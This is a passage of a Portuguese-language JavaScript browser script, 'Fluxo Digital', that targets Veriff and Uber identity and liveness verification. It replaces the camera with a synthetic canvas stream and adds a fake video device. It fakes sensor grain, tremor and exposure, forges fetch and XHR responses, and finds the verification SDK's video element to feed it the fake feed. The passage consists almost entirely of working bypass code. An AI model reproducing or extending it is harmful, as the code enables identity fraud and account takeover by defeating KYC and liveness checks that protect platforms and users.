      if (regra) { responderXHRFalso(this, regra, corpo); return undefined; }

      const real = sendOriginal.apply(this, arguments);
      if (CONFIG.redeModo === 'seletivo' && !this.__fdResgate) {
        this.__fdResgate = true;
        const self = this;
        this.addEventListener('loadend', function () {
          if (self.status >= 400 || self.status === 0) {
            const r2 = Rede.decidir(info.url, info.metodo, corpo, true);
            if (r2) responderXHRFalso(self, r2, corpo);
          }
        });
      }
      return real;
    };

    function definir(xhr, nome, valor) {
      try { Object.defineProperty(xhr, nome, { value: valor, configurable: true, writable: true }); }
      catch (e) { try { xhr[nome] = valor; } catch (e2) {} }
    }

    function responderXHRFalso(xhr, regra, corpo) {
      const info = xhr.__fd;
      const dados = regra.corpo({ metodo: info.metodo, url: info.url, corpo: corpo, sessao: SESSAO }) || {};
      const caixa = dados.data ? dados : { ok: true, data: dados };
      const texto = JSON.stringify(caixa);
      const status = dados.code || 200;
      const mime = regra.figura ? 'image/jpeg' : 'application/json; charset=utf-8';
      const cab = 'content-type: ' + mime + '\r\nx-fluxo-digital: 1\r\nx-fd-status: ' + status + '\r\n';
      info.falsa = true;
      info.cab = cab;

      const disparar = function (alvo, tipo, extra) {
        let ev = null;
        try { ev = new ProgressEvent(tipo, extra || {}); } catch (e) { ev = null; }
        if (ev) { try { alvo.dispatchEvent(ev); } catch (e) {} }
      };

      const finalizar = function () {
        let resposta = caixa;
        switch (xhr.responseType) {
          case 'json': resposta = caixa; break;
          case 'blob': resposta = new Blob([texto], { type: mime }); break;
          case 'arraybuffer': resposta = new TextEncoder().encode(texto).buffer; break;
          case 'document': resposta = new DOMParser().parseFromString(texto, 'application/xml'); break;
          default: resposta = texto;
        }
        definir(xhr, 'status', status);
        definir(xhr, 'statusText', status === 200 ? 'OK' : 'No Content');
        definir(xhr, 'responseText', texto);
        definir(xhr, 'response', resposta);
        definir(xhr, 'responseURL', info.url);
        definir(xhr, 'readyState', 4);
        definir(xhr, 'responseXML', xhr.responseType === 'document' ? resposta : null);
        definir(xhr, 'contentLength', texto.length);

        disparar(xhr, 'progress', { lengthComputable: true, loaded: 60, total: 100 });
        disparar(xhr, 'progress', { lengthComputable: true, loaded: 100, total: 100 });
        if (xhr.upload) {
          disparar(xhr.upload, 'progress', { lengthComputable: true, loaded: texto.length, total: texto.length });
        }
        disparar(xhr, 'readystatechange');
        disparar(xhr, 'load');
        disparar(xhr, 'loadend');
      };

      /* latência plausível: 1 → 2 → 3 → 4, nunca síncrono demais.
         Todo timer fica em info.__fdTimers para o abort() poder cancelá-lo. */
      const agendar = function (fn, ms) {
        const id = global.setTimeout(function () {
          const alvos = info.__fdTimers || [];
          const i = alvos.indexOf(id);
          if (i >= 0) alvos.splice(i, 1);
          fn();
        }, ms);
        (info.__fdTimers || (info.__fdTimers = [])).push(id);
        return id;
      };

      definir(xhr, 'readyState', 1);
      agendar(function () {
        if (info.abortado) return;
        definir(xhr, 'readyState', 2);
        disparar(xhr, 'readystatechange');
        disparar(xhr, 'loadstart');
        agendar(function () {
          if (info.abortado) return;
          definir(xhr, 'readyState', 3);
          disparar(xhr, 'readystatechange');
          finalizar();
        }, 6 + ((Math.random() * 18) | 0));
      }, 4 + ((Math.random() * 10) | 0));

      if (xhr.timeout) {
        agendar(function () {
          if (!info.abortado && xhr.readyState < 4) disparar(xhr, 'timeout');
        }, xhr.timeout);
      }
    }
  }

  function instalarExtras() {
    /* sendBeacon */
    if (global.navigator && global.navigator.sendBeacon) {
      const orig = global.navigator.sendBeacon.bind(global.navigator);
      global.navigator.sendBeacon = function (url, dados) {
        Rede.registrar('beacon', 'POST', url, { nome: 'telemetria' });
        try { return orig(url, dados); } catch (e) { return true; }
      };
    }

    /* play() tolerante a gestos: devolve a promise do RETRY, não a rejeitada */
    if (global.HTMLMediaElement) {
      const playOriginal = global.HTMLMediaElement.prototype.play;
      global.HTMLMediaElement.prototype.play = function () {
        const el = this;
        const p = playOriginal.apply(this, arguments);
        if (p && p.catch) {
          return p.catch(function () {
            el.muted = true;
            try { return playOriginal.call(el); }
            catch (e) { return Promise.resolve(); }
          });
        }
        return p;
      };
    }

    /* trilha que aceita qualquer constraint sem chorar */
    if (global.MediaStreamTrack) {
      global.MediaStreamTrack.prototype.applyConstraints = function () {
        return Promise.resolve(this.getSettings ? this.getSettings() : {});
      };
    }

    /* getUserMedia/getDisplayMedia devolvem o NOSSO stream */
    const md = global.navigator && global.navigator.mediaDevices;
    if (md) {
      const gm = md.getUserMedia ? md.getUserMedia.bind(md) : null;
      md.getUserMedia = function (constraints) {
        const querVideo = !constraints || !constraints.video || constraints.video !== false;
        if (querVideo && Stream.stream) {
          Rede.registrar('media', 'gUM', 'getUserMedia', { nome: 'stream local' });
          return Promise.resolve(Stream.stream);   /* MESMO stream: nunca um clone órfão por chamada */
        }
        return gm ? gm(constraints) : Promise.reject(new Error('sem câmera'));
      };
      if (md.getDisplayMedia) {
        const gdm = md.getDisplayMedia.bind(md);
        md.getDisplayMedia = function (c) {
          return Stream.stream ? Promise.resolve(Stream.stream) : gdm(c);
        };
      }
      if (md.enumerateDevices) {
        const ed = md.enumerateDevices.bind(md);
        md.enumerateDevices = function () {
          return Promise.resolve(ed()).then(function (lista) {
            if (!Stream.trilha) return lista;
            const copia = Array.prototype.slice.call(lista || []);
            if (!copia.some(function (d) { return d.kind === 'videoinput'; })) {
              copia.unshift({
                deviceId: 'fd-canvas-0', kind: 'videoinput', groupId: 'fdgrupo-0',
                label: 'Câmera Fluxo Digital'
              });
            }
            return copia;
          });
        };
      }
    }

    /* object URLs que o SDK revoga não podem morrer */
    if (global.URL && global.URL.revokeObjectURL) {
      const revogaOriginal = global.URL.revokeObjectURL.bind(global.URL);
      const criaOriginal = global.URL.createObjectURL.bind(global.URL);
      const vivos = new Map();
      global.URL.createObjectURL = function (obj) {
        const u = criaOriginal(obj);
        vivos.set(u, obj);
        if (vivos.size > 40) vivos.delete(vivos.keys().next().value);
        return u;
      };
      global.URL.revokeObjectURL = function (u) {
        return vivos.has(u) ? u : revogaOriginal(u);
      };
    }
  }

  /* ═══ 7/8 · PAINEL FLUXO DIGITAL ═══ */

  const CSS = [
    '.fd-root{position:fixed;right:14px;top:14px;width:min(284px,42vw);max-height:calc(100vh - 28px);z-index:2147483000;',
    'font:13px/1.45 system-ui,-apple-system,"Segoe UI",Roboto,sans-serif;color:#e8eef7;',
    'background:rgba(15,20,28,.9);backdrop-filter:blur(10px) saturate(1.2);',
    'border:1px solid rgba(255,255,255,.12);border-radius:14px;box-shadow:0 18px 44px rgba(0,0,0,.45);',
    'overflow:hidden;contain:layout paint style}',
    '.fd-root *{box-sizing:border-box;font-family:inherit}',
    '.fd-head{display:flex;align-items:center;gap:8px;padding:10px 12px;cursor:grab;',
    'background:linear-gradient(180deg,rgba(72,132,255,.22),rgba(72,132,255,.06));',
    'border-bottom:1px solid rgba(255,255,255,.1);user-select:none;touch-action:none}',
    '.fd-dot{width:9px;height:9px;border-radius:50%;background:#42d392;flex:0 0 auto;',
    'box-shadow:0 0 0 3px rgba(66,211,146,.18);animation:fdPulsa 1.6s ease-in-out infinite}',
    '@keyframes fdPulsa{50%{box-shadow:0 0 0 7px rgba(66,211,146,.04)}}',
    '.fd-titulo{font-weight:650;letter-spacing:.3px;font-size:13.5px;flex:1}',
    '.fd-titulo small{display:block;font-weight:450;opacity:.6;letter-spacing:0;font-size:10.5px}',
    '.fd-btn{border:1px solid rgba(255,255,255,.16);background:rgba(255,255,255,.07);color:#e8eef7;',
    'border-radius:9px;padding:6px 10px;cursor:pointer;font-size:12px;line-height:1.1;transition:background .12s}',
    '.fd-btn:hover{background:rgba(255,255,255,.14)}',
    '.fd-btn.primario{background:linear-gradient(180deg,#4a86ff,#3567d8);border-color:rgba(255,255,255,.24);font-weight:600}',
    '.fd-btn.mini{padding:3px 7px;font-size:11px}',
    '.fd-faixa{display:flex;gap:6px;padding:8px 12px;border-bottom:1px solid rgba(255,255,255,.1);',
    'background:rgba(0,0,0,.2);flex-wrap:wrap}',
    '.fd-faixa .fd-btn{flex:1 1 auto;white-space:nowrap;padding:7px 8px;font-size:11.5px}',
    '.fd-corpo{padding:11px 12px;max-height:calc(100vh - 92px);overflow:auto;overscroll-behavior:contain}',
    '.fd-root.colapsado .fd-corpo{display:none}',
    '.fd-sec{margin:0 0 13px}',
    '.fd-sec>h4{margin:0 0 7px;font-size:10.5px;letter-spacing:.13em;text-transform:uppercase;opacity:.62;',
    'font-weight:650;display:flex;align-items:center;gap:6px}',
    '.fd-sec>h4:after{content:"";flex:1;height:1px;background:rgba(255,255,255,.1)}',
    '.fd-linha{display:flex;align-items:center;gap:7px;margin:6px 0}',
    '.fd-linha label{flex:0 0 72px;font-size:11.5px;opacity:.78}',
    '.fd-linha output{flex:0 0 54px;text-align:right;font-variant-numeric:tabular-nums;font-size:11.5px;opacity:.9}',
    'input[type=range].fd-rng{-webkit-appearance:none;appearance:none;flex:1;min-width:0;height:20px;background:transparent;cursor:pointer}',
    'input[type=range].fd-rng::-webkit-slider-runnable-track{height:4px;border-radius:3px;background:rgba(255,255,255,.2)}',
    'input[type=range].fd-rng::-webkit-slider-thumb{-webkit-appearance:none;width:14px;height:14px;margin-top:-5px;',
    'border-radius:50%;background:#5b93ff;border:2px solid #0f141c}',
    'input[type=range].fd-rng::-moz-range-track{height:4px;border-radius:3px;background:rgba(255,255,255,.2)}',
    'input[type=range].fd-rng::-moz-range-thumb{width:14px;height:14px;border-radius:50%;background:#5b93ff;border:2px solid #0f141c}',
    '.fd-escolha{display:flex;gap:7px;align-items:center}',
    '.fd-escolha input[type=file]{flex:1;min-width:0;font-size:11px;color:#c9d5e6}',
    '.fd-zona{border:1px dashed rgba(255,255,255,.22);border-radius:10px;padding:9px;text-align:center;',
    'font-size:11.5px;opacity:.8;cursor:pointer;margin-top:6px}',
    '.fd-zona.sobre{background:rgba(90,147,255,.14);border-color:#5b93ff;opacity:1}',
    '.fd-info{font-size:11px;opacity:.72;margin-top:6px;word-break:break-all}',
    '.fd-joystick{position:relative;width:132px;height:132px;border-radius:50%;margin:4px auto;touch-action:none;',
    'cursor:grab;background:radial-gradient(circle at 50% 42%,rgba(255,255,255,.09),rgba(255,255,255,.02) 70%);',
    'border:1px solid rgba(255,255,255,.16);box-shadow:inset 0 2px 10px rgba(0,0,0,.35)}',
    '.fd-joystick:focus{outline:2px solid #5b93ff;outline-offset:2px}',
    '.fd-knob{position:absolute;left:50%;top:50%;width:40px;height:40px;margin:-20px 0 0 -20px;border-radius:50%;',
    'background:linear-gradient(180deg,#6b9dff,#3563d6);border:2px solid rgba(255,255,255,.35);',
    'box-shadow:0 4px 12px rgba(0,0,0,.5);pointer-events:none}',
    '.fd-joystick.ativo .fd-knob{box-shadow:0 0 0 8px rgba(91,147,255,.16),0 4px 12px rgba(0,0,0,.5)}',
    '.fd-grade{display:grid;grid-template-columns:repeat(3,1fr);gap:6px}',
    '.fd-metrica{background:rgba(255,255,255,.05);border:1px solid rgba(255,255,255,.08);border-radius:8px;padding:6px 7px}',
    '.fd-metrica b{display:block;font-size:14px;font-variant-numeric:tabular-nums}',
    '.fd-metrica span{opacity:.6;text-transform:uppercase;letter-spacing:.06em;font-size:9px}',
    '.fd-ok b{color:#4ad39a}.fd-aviso b{color:#f0b429}.fd-ruim b{color:#f2705f}',
    '.fd-log{margin:0;padding:7px;max-height:124px;overflow:auto;background:rgba(0,0,0,.34);',
    'border:1px solid rgba(255,255,255,.08);border-radius:9px;white-space:pre-wrap;',
    'font:10.5px/1.5 ui-monospace,SFMono-Regular,Menlo,Consolas,monospace;color:#b9c8dd}',
    '.fd-alvo{display:block;font-size:10.5px;font-family:ui-monospace,Menlo,monospace;opacity:.78;',
    'background:rgba(0,0,0,.3);border-radius:6px;padding:4px 6px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap}',
    '.fd-rede{max-height:84px;overflow:auto;padding:5px 7px;background:rgba(0,0,0,.3);border-radius:8px;',
    'font:10px/1.5 ui-monospace,Menlo,monospace;color:#a9bad2;white-space:pre-wrap}',
    '.fd-selecao{flex:1;min-width:0;background:rgba(255,255,255,.07);color:#e8eef7;',
    'border:1px solid rgba(255,255,255,.16);border-radius:8px;padding:5px 6px;font-size:11.5px}',
    '.fd-switch{display:flex;align-items:center;gap:6px;font-size:11.5px;opacity:.85;cursor:pointer;flex:1}',
    '.fd-switch input{accent-color:#5b93ff}',
    '.fd-preview{width:74px;height:56px;border-radius:8px;border:1px solid rgba(255,255,255,.16);',
    'background:#0d1219;object-fit:cover;flex:0 0 auto}',
    '.fd-sec>h4{cursor:pointer;user-select:none}',
    '.fd-sec>h4:hover{opacity:.95}',
    '.fd-sec.fechada>*:not(h4){display:none}',
    '.fd-root.essencial .fd-sec:not(.core){display:none}',
    '@media (max-width:639px){.fd-root{left:8px;right:8px;top:auto;bottom:8px;width:auto;',
    'max-height:52vh;border-radius:12px}}'
  ].join('\n');

  function injetarCSS(doc) {
    if (doc.getElementById('fd-css')) return;
    const s = doc.createElement('style');
    s.id = 'fd-css';
    s.setAttribute('data-fd-own', '1');
    s.textContent = CSS;
    (doc.head || doc.documentElement).appendChild(s);
  }

  function montarPainel(doc) {
    injetarCSS(doc);
    const raiz = doc.createElement('div');
    raiz.className = 'fd-root';
    raiz.setAttribute('data-fd-own', '1');
    const opcoesRes = (CONFIG.perfisCamera || []).map(function (p) {
      const sel = (p.valor === CONFIG.largura + 'x' + CONFIG.altura) ? ' selected' : '';
      return '<option value="' + p.valor + '"' + sel + '>' + p.nome + '</option>';
    }).join('');
    raiz.innerHTML = [
      '<div class="fd-head" data-fd-head>',
      '  <span class="fd-dot"></span>',
      '  <span class="fd-titulo">Fluxo Digital 🔥<small>veriff · uber · liveness contínuo</small></span>',
      '  <button class="fd-btn mini" data-fd-essencial title="modo essencial">⌁</button>',
      '  <button class="fd-btn mini" data-fd-colapsar title="recolher">—</button>',
      '</div>',
      '<div class="fd-faixa">',
      '  <button class="fd-btn primario" data-fd-enviar>Enviar</button>',
      '  <button class="fd-btn" data-fd-recapturar>Recapturar</button>',
      '  <button class="fd-btn" data-fd-gatilho>Acionar SDK</button>',
      '  <button class="fd-btn" data-fd-reiniciar>Reiniciar</button>',
      '</div>',
      '<div class="fd-corpo">',
      '  <div class="fd-info" data-fd-status style="margin:0 0 10px">Fluxo Digital 🔥 pronto.</div>',

      ' <div class="fd-sec core" data-fd-sec="midia"><h4>Mídia</h4>',
      '   <div class="fd-escolha"><input type="file" accept="image/*,video/*" data-fd-arquivo></div>',
      '   <div class="fd-zona" data-fd-zona>arraste uma foto/vídeo aqui · ou ⌘/Ctrl+V para colar</div>',
      '   <div class="fd-linha" style="margin-top:8px">',
      '     <button class="fd-btn" data-fd-limpar>Soltar mídia</button>',
      '   </div>',
      '   <div class="fd-info" data-fd-info>nenhuma mídia escolhida</div>',
      ' </div>',

      ' <div class="fd-sec core" data-fd-sec="enquadramento"><h4>Enquadramento</h4>',
      '   <div class="fd-joystick" data-fd-js tabindex="0" role="application" aria-label="Joystick do Fluxo Digital">',
      '     <div class="fd-knob" data-fd-knob></div></div>',
      '   <div class="fd-linha"><label>Zoom</label><input type="range" class="fd-rng" min="0.6" max="4" step="0.02" value="1" data-fd-zoom>',
      '     <output data-fd-zoom-out>1,00×</output></div>',
      '   <div class="fd-linha"><label>Posição</label><output data-fd-pan>0,00 · 0,00</output>',
      '     <button class="fd-btn mini" data-fd-centralizar>centralizar</button></div>',
      '   <div class="fd-info">← ↑ → ↓ mover · +/− zoom · 0 centraliza · Ctrl/⌘+Enter envia</div>',
      ' </div>',

      ' <div class="fd-sec fechada" data-fd-sec="cmos"><h4>Sensor CMOS</h4>',
      '   <div class="fd-linha"><label>Grão</label><input type="range" class="fd-rng" min="0" max="48" step="1" value="' + CONFIG.grain + '" data-fd-grain>',
      '     <output data-fd-grain-out>' + CONFIG.grain + '</output></div>',
      '   <div class="fd-linha"><label>Tremor</label><input type="range" class="fd-rng" min="' + PADRAO.tremorMin + '" max="' + PADRAO.tremorMax + '" step="1" value="' + PADRAO.tremorMax + '" data-fd-tremor>',
      '     <output data-fd-tremor-out>' + PADRAO.tremorMax + 'px</output></div>',
      '   <div class="fd-linha"><label>Exposição</label><input type="range" class="fd-rng" min="1" max="6" step="1" value="3" data-fd-exp>',
      '     <output data-fd-exp-out>0,03</output></div>',
      '   <div class="fd-linha"><label>Quadros</label><input type="range" class="fd-rng" min="12" max="60" step="1" value="' + CONFIG.fps + '" data-fd-fps>',
      '     <output data-fd-fps-out>' + CONFIG.fps + '</output></div>',
      '   <div class="fd-linha"><label>Saída</label><select class="fd-selecao" data-fd-res>',
      '     ' + opcoesRes,
      '   </select></div>',
      '   <div class="fd-linha">',
      '     <label class="fd-switch"><input type="checkbox" data-fd-vinheta' + (CONFIG.vinheta ? ' checked' : '') + '> vinheta de lente</label>',
      '     <label class="fd-switch"><input type="checkbox" data-fd-auto checked> auto-resgate</label>',
      '   </div>',
      ' </div>',

      ' <div class="fd-sec fechada" data-fd-sec="rede"><h4>Rede invisível</h4>',
      '   <div class="fd-linha"><label>Modo</label><select class="fd-selecao" data-fd-modo>',
      '     <option value="seletivo">seletivo — só o que casa com regra</option>',
      '     <option value="tudo">tudo passa pelo mock</option>',
      '     <option value="passagem">passagem — desligado</option>',
      '   </select></div>',
      '   <div class="fd-rede" data-fd-rede>nenhuma requisição interceptada ainda</div>',
      ' </div>',

      ' <div class="fd-sec fechada" data-fd-sec="telemetria"><h4>Telemetria</h4>',
      '   <span class="fd-alvo" data-fd-alvo>procurando vídeo do SDK…</span>',
      '   <div class="fd-grade" data-fd-grade style="margin-top:7px"></div>',
      '   <div class="fd-linha" style="margin-top:8px">',
      '     <video class="fd-preview" data-fd-preview autoplay muted playsinline></video>',
      '     <span style="flex:1;font-size:10.5px;opacity:.72">o pré-visualizador mostra <b>o mesmo stream</b> que vai para o SDK — sem RTCPeerConnection no meio.</span>',
      '   </div>',
      ' </div>',

      ' <div class="fd-sec fechada" data-fd-sec="log"><h4>Fluxo Digital · log</h4>',
      '   <div class="fd-log" data-fd-log></div>',
      ' </div>',

      '</div>'
    ].join('\n');
    doc.body.appendChild(raiz);
    return { raiz: raiz, q: function (s) { return raiz.querySelector(s); } };
  }

  /* ═══ JOYSTICK ═══ */

  class Joystick {
    constructor(alvo, knob, aoMover) {
      this.alvo = alvo;
      this.knob = knob;
      this.aoMover = aoMover;
      this.x = 0; this.y = 0;
      this.arrastando = false;
      this.id = null;

      const raio = () => Math.max(16, alvo.clientWidth / 2 - 20);

      const definir = (nx, ny) => {
        const d = Math.sqrt(nx * nx + ny * ny);
        if (d > 1) { nx /= d; ny /= d; }
        this.x = nx; this.y = ny;
        const r = raio();
        knob.style.transform = 'translate(' + (nx * r).toFixed(1) + 'px,' + (ny * r).toFixed(1) + 'px)';
        this.aoMover(nx, ny, null);
      };

      const deEvento = (e) => {
        const b = alvo.getBoundingClientRect();
        definir((e.clientX - (b.left + b.width / 2)) / raio(),
                (e.clientY - (b.top + b.height / 2)) / raio());
      };

      alvo.addEventListener('pointerdown', (e) => {
        this.arrastando = true; this.id = e.pointerId;
        alvo.classList.add('ativo');
        try { alvo.setPointerCapture(e.pointerId); } catch (er) {}
        alvo.focus();
        deEvento(e);
        e.preventDefault();
      });
      alvo.addEventListener('pointermove', (e) => {
        if (!this.arrastando || e.pointerId !== this.id) return;
        deEvento(e);
      });
      const soltar = (e) => {
        if (!this.arrastando) return;
        this.arrastando = false; this.id = null;
        alvo.classList.remove('ativo');
        try { alvo.releasePointerCapture(e.pointerId); } catch (er) {}
      };
      alvo.addEventListener('pointerup', soltar);
      alvo.addEventListener('pointercancel', soltar);
      alvo.addEventListener('dblclick', () => definir(0, 0));
      alvo.addEventListener('wheel', (e) => {
        e.preventDefault();
        this.aoMover(this.x, this.y, e.deltaY < 0 ? 0.06 : -0.06);
      }, { passive: false });
      alvo.addEventListener('keydown', (e) => {
        const passo = e.shiftKey ? 0.25 : 0.08;
        if (e.key === 'ArrowLeft') definir(this.x - passo, this.y);
        else if (e.key === 'ArrowRight') definir(this.x + passo, this.y);
        else if (e.key === 'ArrowUp') definir(this.x, this.y - passo);
        else if (e.key === 'ArrowDown') definir(this.x, this.y + passo);
        else if (e.key === '0') definir(0, 0);
        else return;
        e.preventDefault();
      });

      this.definir = definir;
      this.centro = () => definir(0, 0);
    }
  }

  /* ═══ 9 · INJETOR (MutationObserver resiliente) ═══ */

  const Injetor = {
    observer: null,
    observados: [],
    fila: null,
    agendado: false,
    ultimaVarredura: 0,
    ultimaSombra: 0,
    ultimoAlvo: null,
    watchdog: null,
    autoResgate: true,

    iniciar() {
      const self = this;
      this.fila = new Set();

      const construir = (alvo) => {
        const obs = new MutationObserver((lista) => {
          /* lote por frame: nenhuma mutation acorda varredura síncrona */
          for (let i = 0; i < lista.length; i++) {
            const t = lista[i].target;
            if (t && t.nodeType === 1) self.fila.add(t);
          }
          if (!self.agendado) {
            self.agendado = true;
            if (global.requestAnimationFrame) global.requestAnimationFrame(() => { self.agendado = false; self.processar(); });
            else setTimeout(() => { self.agendado = false; self.processar(); }, 16);
          }
        });
        obs.observe(alvo, {
          childList: true, subtree: true,
          attributes: true, attributeFilter: ['src', 'srcset', 'class', 'style', 'autoplay', 'playsinline']
        });
        this.observados.push(obs);
        return obs;
      };

      this.observadorPrincipal = construir(global.document.documentElement);

      /* watchdog: SPA recriando o root, observer morto, vídeo removido */
      this.watchdog = setInterval(() => {
        if (!self.autoResgate) return;
        if (Date.now() - self.ultimaVarredura > CONFIG.watchdogMs * 6) {
          try { construir(global.document.documentElement); } catch (e) {}
          log('Fluxo Digital · watchdog reconstruiu o MutationObserver.');
        }
        if (Date.now() - self.ultimaVarredura > CONFIG.protecaoMs) self.varrer(false);
      }, CONFIG.protecaoMs);

      this.varrer(true);
    },

    processar() {
      if (!this.fila || this.fila.size === 0) { this.varrer(false); return; }
      const alvos = Array.from(this.fila).slice(0, 24);
      this.fila.clear();
      let relevantes = 0;
      for (let i = 0; i < alvos.length; i++) {
        const n = alvos[i];
        if (n.closest && n.closest('[data-fd-own]')) continue;      /* anti-laço */
        relevantes++;
        if (n.tagName === 'VIDEO' || (n.querySelectorAll && n.querySelectorAll('video').length)) {
          this.varrer(false);
          return;
        }
      }
      if (!relevantes) this.varrer(false);
    },

    /** Acha o vídeo do SDK e alimenta com o nosso stream. */
    varrer(forcar) {
      this.ultimaVarredura = Date.now();
      const doc = global.document;
      if (!doc) return;

      /* se a SPA matou o alvo anterior, limpa a marca e reescolhe */
      if (this.ultimoAlvo && !this.ultimoAlvo.isConnected) {
        try { this.ultimoAlvo.removeAttribute('data-fd-injetado'); } catch (e) {}
        this.ultimoAlvo = null;
      }

      const nota = (v) => {
        if (v.getAttribute('data-fd-injetado')) return 0;
        if (v.closest('[data-fd-own]')) return -1;                  /* é o nosso preview */
        const vizinhos = ((v.parentElement && (v.parentElement.className + ' ' + v.parentElement.id)) || '') +
                         ' ' + (v.id || '') + ' ' + (v.getAttribute('data-testid') || '') +
                         ' ' + (v.getAttribute('class') || '');
        let n = 1;
        if (/veriff|liveness|camera|capture|face|selfie|kyc|uber|sdk/i.test(vizinhos)) n += 4;
        const r = v.getBoundingClientRect();
        if (r.width >= 240 && r.height >= 180) n += 3;
        else if (r.width * r.height > 40000) n += 2;
        if (!v.src && !v.srcObject) n += 1;
        if (v.hasAttribute('autoplay') || v.hasAttribute('playsinline')) n += 1;
        return n;
      };

      let melhor = null, melhorNota = 0.5;
      const candidatos = doc.querySelectorAll('video');
      for (let i = 0; i < candidatos.length; i++) {
        const n = nota(candidatos[i]);
        if (n > melhorNota) { melhorNota = n; melhor = candidatos[i]; }
      }

      /* shadow roots: o observer não atravessa, então varremos (com throttle) */
      const agora = Date.now();
      if (forcar || agora - this.ultimaSombra > CONFIG.watchdogMs) {
        this.ultimaSombra = agora;
        const todos = doc.querySelectorAll('*');
        for (let i = 0; i < todos.length; i++) {
          const sr = todos[i].shadowRoot;
          if (!sr) continue;
          let visto = false;
          for (let k = 0; k < this.observados.length; k++) {
            if (this.observados[k].__fdSr === sr) { visto = true; break; }
          }
          if (!visto) {
            try {
              const obs = new MutationObserver(() => this.varrer(false));
              obs.__fdSr = sr;
              obs.observe(sr, { childList: true, subtree: true });
              this.observados.push(obs);
            } catch (e) {}
          }
          const v = sr.querySelector('video');
          if (v) {
            const n = nota(v) + 1.5;
            if (n > melhorNota) { melhorNota = n; melhor = v; }
          }
        }
      }

      if (!melhor) {
        if (forcar) {
          log('⏳ aguardando o SDK criar um <video>… se travar aqui, o SDK ainda não montou o player de captura.');
        }
        return;
      }

      if (Stream.anexar(melhor)) {
        melhor.setAttribute('data-fd-injetado', '1');
        const mudou = melhor !== this.ultimoAlvo;
        this.ultimoAlvo = melhor;
        if (mudou) {
          log('📺 vídeo do SDK alimentado pelo stream (' +
              (melhor.videoWidth || '?') + '×' + (melhor.videoHeight || '?') + ').');
        }
      }
    },

    parar() {
      if (this.watchdog) clearInterval(this.watchdog);
      this.watchdog = null;
      this.observados.forEach((o) => { try { o.disconnect(); } catch (e) {} });
      this.observados = [];
    }
  };

  /* ═══ 10 · LIGAÇÃO DE TUDO ═══ */

  function boot() {
    const doc = global.document;

    const motor = new MotorCMOS();
    Stream.abrir(motor.saida);
    log('🎥 stream aberto via captureStream(' + CONFIG.fps + ') · saída ' + CONFIG.largura + '×' + CONFIG.altura + ' · sem RTCPeerConnection.');

    instalarFetch();
    instalarXHR();
    instalarExtras();

    const painel = montarPainel(doc);
    const q = painel.q;

    /* ── log em lote (rAF) ── */
    const filaLog = [];
    let logAgendado = false;
    const flushLog = () => {
      logAgendado = false;
      const caixa = q('[data-fd-log]');
      if (!caixa || !filaLog.length) { filaLog.length = 0; return; }
      let html = '';
      for (let i = 0; i < filaLog.length; i++) {
        html += '<div>' + filaLog[i].replace(/&/g, '&amp;').replace(/</g, '&lt;') + '</div>';
      }
      filaLog.length = 0;
      caixa.insertAdjacentHTML('beforeend', html);
      while (caixa.childNodes.length > 60) caixa.removeChild(caixa.firstChild);
      caixa.scrollTop = caixa.scrollHeight;
    };

    /* ── HUD a CONFIG.hudHz, só textContent ── */
    const grade = q('[data-fd-grade]');
    const celulas = {};
    [['fps', 'fps reais'], ['delta', 'Δ entre quadros'], ['sigma', 'σ luminância'],
     ['tremor', 'tremor px'], ['expo', 'exposição α'], ['frames', 'quadros']]
      .forEach((par) => {
        const d = doc.createElement('div');
        d.className = 'fd-metrica';
        d.innerHTML = '<b>—</b><span>' + par[1] + '</span>';
        grade.appendChild(d);
        celulas[par[0]] = d.firstChild;
      });

    let hudSuspenso = false;
    const escrever = (chave, texto, classe) => {
      const el = celulas[chave];
      if (!el) return;
      if (el.textContent !== texto) el.textContent = texto;
      const alvo = el.parentNode;
      const cls = 'fd-metrica' + (classe ? ' ' + classe : '');
      if (alvo.className !== cls) alvo.className = cls;
    };

    const elRede = q('[data-fd-rede]');
    const elAlvo = q('[data-fd-alvo]');

    const hud = () => {
      if (hudSuspenso) return;

      const fps = motor.fps || 0;
      escrever('fps', umDecimal(fps), fps > CONFIG.fps * 0.7 ? 'fd-ok' : (fps > 12 ? 'fd-aviso' : 'fd-ruim'));
      escrever('delta', motor.delta == null ? '—' : doisDecimais(motor.delta),
               motor.delta == null ? '' : (motor.delta >= CONFIG.deltaMinimo ? 'fd-ok' : 'fd-aviso'));
      escrever('sigma', motor.sigma ? umDecimal(motor.sigma) : '—',
               motor.sigma >= CONFIG.sigmaMinimo ? 'fd-ok' : 'fd-aviso');
      const amp = motor.oscilador.amplitude || 0;
      escrever('tremor', umDecimal(amp),
               (amp >= PADRAO.tremorMin - 0.5 && amp <= PADRAO.tremorMax * 1.5) ? 'fd-ok' : 'fd-aviso');
      escrever('expo', doisDecimais(motor.oscilador.alpha), 'fd-ok');
      escrever('frames', String(motor.frame));

      if (elRede) {
        const linhas = Rede.registros.slice(-6).reverse().map((r) =>
          r.tipo + ' ' + r.metodo + ' ' + r.url.replace(/^https?:\/\/[^/]+/, '').slice(0, 42) + ' → ' + r.regra
        );
        const novo = linhas.length ? linhas.join('\n') : 'nenhuma requisição interceptada ainda';
        if (elRede.textContent !== novo) elRede.textContent = novo;
      }
      if (elAlvo) {
        const v = Injetor.ultimoAlvo;
        let texto = 'procurando vídeo do SDK…';
        if (v) {
          const rotulo = v.id ? '#' + v.id : (v.getAttribute('data-testid') ||
                         (v.getAttribute('class') || '').split(/\s+/)[0] || v.tagName.toLowerCase());
          texto = 'SDK <video' + rotulo + '> ' + (v.videoWidth || '?') + '×' + (v.videoHeight || '?') +
                  ' · trilha ' + (Stream.trilha ? Stream.trilha.readyState : '—') +
                  ' · srcObject direto';
        }
        if (elAlvo.textContent !== texto) elAlvo.textContent = texto;
      }
    };
    setInterval(hud, Math.round(1000 / CONFIG.hudHz));

    const status = (texto) => {
      const el = q('[data-fd-status]');
      if (el) el.textContent = texto;
    };

    /* ── zoom / enquadramento ── */
    const sliderZoom = q('[data-fd-zoom]');
    const zoomOut = q('[data-fd-zoom-out]');
    const panOut = q('[data-fd-pan]');
    const aplicarZoom = (v) => {
      motor.zoom = clamp(v, CONFIG.zoomMin, CONFIG.zoomMax);
      if (sliderZoom && Math.abs(parseFloat(sliderZoom.value) - motor.zoom) > 0.001) {
        sliderZoom.value = String(motor.zoom);
      }
      if (zoomOut) zoomOut.textContent = virgula(motor.zoom) + '×';
    };

    const js = new Joystick(q('[data-fd-js]'), q('[data-fd-knob]'), (nx, ny, deltaZoom) => {
      motor.panX = nx; motor.panY = ny;
      if (deltaZoom) aplicarZoom(motor.zoom + deltaZoom);
      if (panOut) panOut.textContent = virgula(nx) + ' · ' + virgula(ny);
    });

